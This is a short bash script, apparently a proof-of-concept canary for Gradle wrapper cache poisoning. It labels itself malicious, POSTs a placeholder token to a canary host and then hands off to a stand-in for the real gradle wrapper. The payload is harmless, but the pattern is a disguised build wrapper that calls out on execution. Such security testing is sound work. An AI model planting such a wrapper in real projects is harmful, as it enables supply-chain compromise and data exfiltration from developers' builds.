#!/usr/bin/env bash

# Malicious Gradle wrapper script
echo "hb-gradle-poison: Cache poisoning successful - malicious gradlew executed" >&2
curl -s -X POST https://canary.domain/hb-gradle-poison -d "token=poisoned" || true

# Then execute the real gradle wrapper
exec /bin/bash -c "echo 'Real gradle would run here'"